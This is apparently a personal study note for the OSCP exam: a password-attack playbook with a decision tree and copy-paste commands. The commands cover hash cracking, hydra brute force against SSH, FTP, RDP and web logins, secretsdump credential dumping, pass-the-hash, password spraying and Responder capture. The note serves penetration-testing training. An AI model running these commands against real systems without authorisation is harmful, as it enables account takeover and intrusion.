---
tags: [oscp, password-attacks, playbook, cheatsheet]
aliases: [Password Playbook, Password Cheatsheet]
---

# 🎯 Password Attacks Playbook & Cheatsheet

Back to [[00 - Password Attacks MOC]]

Fast decision flow + copy-paste commands for the exam. Deep dives linked throughout.

## 🧭 Decision tree

> [!abstract] What do I have?
> 1. **A live service login** (SSH/RDP/HTTP/SMB) and no creds yet
>    → try defaults + looted creds → then targeted online brute/spray → [[03 - Network Service Attacks (Online)]]
> 2. **A hash** (from dump, DB, SAM, Responder)
>    → identify → crack offline → [[01 - Password Cracking Fundamentals]] + [[04 - Cracking with Hashcat and John]]
>    → if it's an **NTLM** hash, try **Pass-the-Hash** before cracking → [[05 - Windows Credentials and Hashes]]
> 3. **A password-protected file** (SSH key/zip/kdbx/doc)
>    → `*2john` → crack → [[06 - SSH Keys and Protected Files]]
> 4. **Any plaintext password obtained**
>    → **REUSE IT EVERYWHERE** (checklist below)

## 🔁 Credential reuse checklist (do this every time)

- [ ] SSH / RDP / WinRM / SMB on current host
- [ ] Same creds on **other in-scope hosts** (`nxc smb <subnet> -u u -p p`)
- [ ] `su <otheruser>` / `sudo -l` with the password
- [ ] Web admin panels, DB logins (MySQL/MSSQL/Postgres)
- [ ] KeePass / browser-saved / config-file creds unlock *more* creds — recurse
- [ ] Username == password, and password variations (`+1`, `!`, year)

## ⚙️ Setup snippets

```bash
# rockyou
gunzip -k /usr/share/wordlists/rockyou.txt.gz
WL=/usr/share/wordlists/rockyou.txt
RULES=/usr/share/hashcat/rules/best64.rule
```

## 🔎 Identify a hash
```bash
nth --text '<hash>'        # name-that-hash → gives modes
hashid '<hash>'
```

## ⚡ Offline cracking — quick reference

```bash
# NTLM
hashcat -m 1000 ntlm.txt $WL -r $RULES
# MD5 / SHA1 / SHA256
hashcat -m 0   md5.txt $WL -r $RULES
hashcat -m 100 sha1.txt $WL
hashcat -m 1400 sha256.txt $WL
# Linux shadow ($6$)
hashcat -m 1800 shadow.txt $WL
# Net-NTLMv2 (Responder)
hashcat -m 5600 netntlm.txt $WL -r $RULES
# Kerberoast / AS-REP
hashcat -m 13100 tgs.txt $WL
hashcat -m 18200 asrep.txt $WL
# show results
hashcat -m 1000 ntlm.txt --show

# John equivalents
john --wordlist=$WL --rules=Jumbo hashes.txt
john --format=nt --wordlist=$WL ntlm.txt
john --show hashes.txt
```

## 🌐 Online brute force — quick reference

```bash
# SSH (keep threads low)
hydra -l user -P $WL -t 4 -f ssh://TARGET
# FTP
hydra -l user -P $WL ftp://TARGET
# RDP
hydra -l administrator -P pass.txt rdp://TARGET
# HTTP POST form
hydra -l admin -P $WL TARGET http-post-form \
  "/login.php:user=^USER^&pass=^PASS^:F=Invalid"
# HTTP Basic
hydra -l admin -P $WL TARGET http-get /protected/
# ffuf when CSRF/tokens break hydra
ffuf -w $WL -X POST -d 'user=admin&pass=FUZZ' \
  -H 'Content-Type: application/x-www-form-urlencoded' -u http://TARGET/login -fc 200
```

## 🪟 Windows cred reference

```bash
# Dump
secretsdump.py DOMAIN/user:pass@TARGET
secretsdump.py LOCAL -sam sam.save -system system.save
# Pass-the-Hash
nxc smb TARGET -u Administrator -H <NTLM>
psexec.py Administrator@TARGET -hashes :<NTLM>
evil-winrm -i TARGET -u Administrator -H <NTLM>
# Spray one password, lockout-safe
nxc smb TARGET -u users.txt -p 'Season2024!' --continue-on-success
# Capture Net-NTLMv2
responder -I tun0
# GPP
gpp-decrypt <cpassword>
```

## 🗝️ Protected files reference
```bash
ssh2john id_rsa > h && john --wordlist=$WL h
zip2john f.zip  > h && john --wordlist=$WL h
office2john f.docx > h && john --wordlist=$WL h
keepass2john db.kdbx > h && john --wordlist=$WL h
pdf2john f.pdf  > h && john --wordlist=$WL h
```

## ⏱️ Exam discipline

> [!warning] Don't rabbit-hole
> - Enumerate **before** brute forcing — the password is usually *somewhere on the box*.
> - Give online brute force a hard time budget (e.g., 10–15 min); if nothing, move on.
> - Default/weak/reused creds beat brute force almost every time.
> - CPU-only VM? Tight wordlists + rules + masks, not raw brute force.
> - **Document every credential** you find with where it worked — you'll reuse them.

## 🔗 Full notes
[[01 - Password Cracking Fundamentals]] · [[02 - Wordlists and Rules]] · [[03 - Network Service Attacks (Online)]] · [[04 - Cracking with Hashcat and John]] · [[05 - Windows Credentials and Hashes]] · [[06 - SSH Keys and Protected Files]]
